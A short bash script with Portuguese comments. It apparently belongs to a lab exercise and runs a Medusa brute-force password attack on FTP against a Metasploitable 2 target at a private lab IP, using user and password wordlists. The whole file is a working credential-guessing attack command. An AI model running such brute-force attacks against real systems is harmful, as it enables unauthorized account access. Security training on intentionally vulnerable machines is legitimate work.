#!/usr/bin/env bash
# Cenário 1 - Força bruta em FTP (Metasploitable 2) com Medusa
# Uso: ./ftp_bruteforce.sh [IP_ALVO]
set -euo pipefail

ALVO="${1:-192.168.56.102}"
USERS="wordlists/users.txt"
PASS="wordlists/pass.txt"

echo "[*] Força bruta FTP contra ${ALVO}"
medusa -h "${ALVO}" -U "${USERS}" -P "${PASS}" -M ftp -t 4
# -t 4  -> 4 threads   | adicione -f para parar no primeiro acesso válido
